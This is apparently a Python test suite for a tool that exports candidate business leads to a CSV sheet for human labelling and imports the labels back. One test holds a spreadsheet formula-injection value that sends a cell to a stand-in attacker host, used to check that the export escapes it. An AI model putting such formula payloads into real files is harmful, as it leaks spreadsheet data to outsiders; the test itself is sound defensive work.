from __future__ import annotations

import csv
import io
from datetime import timedelta

import pytest
from hypothesis import given
from hypothesis import strategies as st

from lead_radar.contracts import Label, LeadResult
from lead_radar.labels import (
    SHEET_COLUMNS,
    Sheet,
    SheetEntry,
    SheetError,
    format_import,
    label_changes,
    parse_verdict,
    read_sheet,
    sheet_row,
    write_sheet,
)
from tests.conftest import NOW

HEADER = ",".join(SHEET_COLUMNS)


def lead_result(key: str = "firm.ua", name: str = "Аудит Плюс") -> LeadResult:
    return LeadResult.model_validate(
        {
            "key": key,
            "source_id": "node/1",
            "name": name,
            "category": "office=accountant",
            "category_label": "accounting or audit firm",
            "city": "Київ",
            "website": f"https://{key}/",
            "status": "qualified",
            "reason": "the model's reason, which the sheet must not show",
            "score": 81,
            "priority": "A",
            "checked_at": NOW,
        }
    )


def label(key: str = "firm.ua", *, is_lead: bool = True, note: str = "", run: str = "7") -> Label:
    return Label("p", key, run, is_lead, note, NOW)


def csv_text(*rows: str, header: str = HEADER) -> bytes:
    return "\n".join([header, *rows]).encode("utf-8")


def test_the_sheet_shows_the_firm_and_not_the_decision() -> None:
    data = write_sheet([sheet_row("p", "7", lead_result(), None)])
    assert data.startswith(b"\xef\xbb\xbf")  # Excel shows Cyrillic only with the mark
    [header, row] = list(csv.reader(io.StringIO(data.decode("utf-8-sig"), newline="")))
    assert tuple(header) == SHEET_COLUMNS
    assert dict(zip(header, row, strict=True)) == {
        "name": "Аудит Плюс",
        "website": "https://firm.ua/",
        "category": "accounting or audit firm",
        "city": "Київ",
        "label": "",
        "note": "",
        "key": "firm.ua",
        "profile": "p",
        "run": "7",
    }
    assert "qualified" not in data.decode("utf-8-sig")
    assert "model's reason" not in data.decode("utf-8-sig")


def test_firms_are_listed_by_name_with_their_labels_filled_in() -> None:
    rows = [
        sheet_row("p", "7", lead_result("b.ua", "Бета"), label("b.ua", is_lead=False, note="x")),
        sheet_row("p", "7", lead_result("a.ua", "альфа"), label("a.ua")),
    ]
    sheet = read_sheet(write_sheet(rows))
    assert [(e.key, e.verdict, e.note) for e in sheet.entries] == [
        ("a.ua", "lead", ""),
        ("b.ua", "not_lead", "x"),
    ]


def test_a_cell_a_spreadsheet_would_run_is_written_as_text() -> None:
    hostile = lead_result(name='=HYPERLINK("https://evil.example/?"&A1)')
    data = write_sheet([sheet_row("p", "7", hostile, None)]).decode("utf-8-sig")
    [_, row] = list(csv.reader(io.StringIO(data, newline="")))
    assert row[0] == "'" + hostile.name
    assert row[6] == "firm.ua"


@given(note=st.text(), is_lead=st.booleans(), name=st.text(min_size=1))
def test_labels_and_notes_survive_the_sheet(note: str, is_lead: bool, name: str) -> None:
    row = sheet_row("p", "7", lead_result(name=name), label(is_lead=is_lead, note=note))
    [entry] = read_sheet(write_sheet([row])).entries
    assert (entry.verdict, entry.note) == ("lead" if is_lead else "not_lead", note.strip())
    assert (entry.profile, entry.key, entry.run_id, entry.row) == ("p", "firm.ua", "7", 2)


@pytest.mark.parametrize("delimiter", [";", "\t"])
def test_a_sheet_saved_with_another_separator_is_read(delimiter: str) -> None:
    data = csv_text(
        delimiter.join(["Аудит, Плюс", "", "", "", "Lead", "", "firm.ua", "p", "7"]),
        header=delimiter.join(SHEET_COLUMNS),
    )
    assert [entry.key for entry in read_sheet(data).entries] == ["firm.ua"]


def test_columns_are_found_by_name_in_any_order_and_extra_ones_are_ignored() -> None:
    data = csv_text("7,Так,mine,p,firm.ua", header="Run, LABEL ,my column,profile,key")
    [entry] = read_sheet(data).entries
    assert (entry.verdict, entry.run_id, entry.note) == ("lead", "7", "")


@pytest.mark.parametrize(
    ("text", "verdict"),
    [
        ("lead", "lead"),
        (" YES ", "lead"),
        ("1", "lead"),
        ("ТАК", "lead"),
        ("no", "not_lead"),
        ("Not  a lead", "not_lead"),
        ("0", "not_lead"),
        ("ні", "not_lead"),
        ("?", "unsure"),
        ("Unsure", "unsure"),
        ("maybe", None),
        ("leads", None),
    ],
)
def test_label_words(text: str, verdict: str | None) -> None:
    assert parse_verdict(text) == verdict


def test_every_problem_is_reported_and_nothing_is_imported() -> None:
    data = csv_text(
        "A,,,,lead,,a.ua,p,7",
        "B,,,,maybe,,b.ua,p,7",
        "C,,,,no,,,p,7",
        "D,,,,no,,a.ua,p,7",
    )
    with pytest.raises(SheetError) as raised:
        read_sheet(data)
    message = str(raised.value)
    assert message.startswith("nothing was imported")
    assert "row 3: label 'maybe' is not one of" in message
    assert "row 4: key is empty" in message
    assert "rows 2 and 5 are the same firm (a.ua)" in message


def test_a_long_list_of_problems_is_cut_short() -> None:
    data = csv_text(*(f"F,,,,maybe,,f{n}.ua,p,7" for n in range(15)))
    with pytest.raises(SheetError, match=r"and 5 more$"):
        read_sheet(data)


@pytest.mark.parametrize(
    ("data", "problem"),
    [
        (b"", "the file is empty"),
        (b"  \n", "the file is empty"),
        (b"name,website\nA,a.ua\n", "the first row must be the sheet's header"),
        (b"\nlabel,key,profile,run\n", "the first row must be the sheet's header"),
        ("label,key,profile,run\nтак,a.ua,p,7\n".encode("cp1251"), "not UTF-8"),
        (b'label,key,profile,run\nlead,"a.ua\n', "not a readable CSV"),
    ],
)
def test_a_file_that_is_not_the_sheet_is_refused(data: bytes, problem: str) -> None:
    with pytest.raises(SheetError, match=problem):
        read_sheet(data)


def test_empty_rows_are_skipped_and_a_note_without_a_label_is_reported() -> None:
    data = csv_text("A,,,,,looks good,a.ua,p,7", ",,,,,,,,", "B,,,,,,b.ua,p,7", "")
    sheet = read_sheet(data)
    assert (sheet.entries, sheet.rows, sheet.notes_without_label) == ((), 2, (2,))


def test_an_import_saves_what_changed_and_moves_kept_labels_to_its_run() -> None:
    earlier = NOW - timedelta(days=3)
    existing = [
        Label("p", "same.ua", "8", True, "ok", earlier),
        Label("p", "older.ua", "7", True, "", earlier),
        Label("p", "flip.ua", "7", False, "", earlier),
        Label("p", "clear.ua", "7", True, "", earlier),
    ]
    sheet = Sheet(
        entries=(
            SheetEntry(2, "p", "same.ua", "8", "lead", "ok"),
            SheetEntry(3, "p", "older.ua", "8", "lead", ""),
            SheetEntry(4, "p", "flip.ua", "8", "lead", ""),
            SheetEntry(5, "p", "clear.ua", "8", "unsure", ""),
            SheetEntry(6, "p", "new.ua", "8", "not_lead", "chain"),
            SheetEntry(7, "p", "never.ua", "8", "unsure", ""),
        ),
        rows=7,
        notes_without_label=(9,),
    )
    changes = label_changes(sheet, existing, now=NOW)
    assert changes.saved == (
        Label("p", "older.ua", "8", True, "", earlier),
        Label("p", "flip.ua", "8", True, "", NOW),
        Label("p", "new.ua", "8", False, "chain", NOW),
    )
    assert changes.cleared == (("p", "clear.ua"),)
    assert (changes.added, changes.changed, changes.moved, changes.unchanged) == (1, 1, 1, 1)
    assert sheet.row_of("p", "new.ua") == 6
    assert sheet.row_of("p", "other.ua") is None
    text = format_import(sheet, changes, [*existing[:3], changes.saved[2]])
    assert text.splitlines() == [
        "7 firms read: 1 labels added, 1 changed, 1 cleared, 1 moved to this sheet's run, "
        "1 the same; 2 without a label",
        "rows with a note and no label, left out: 9",
        "labels of p: 4 (2 leads, 2 not)",
    ]
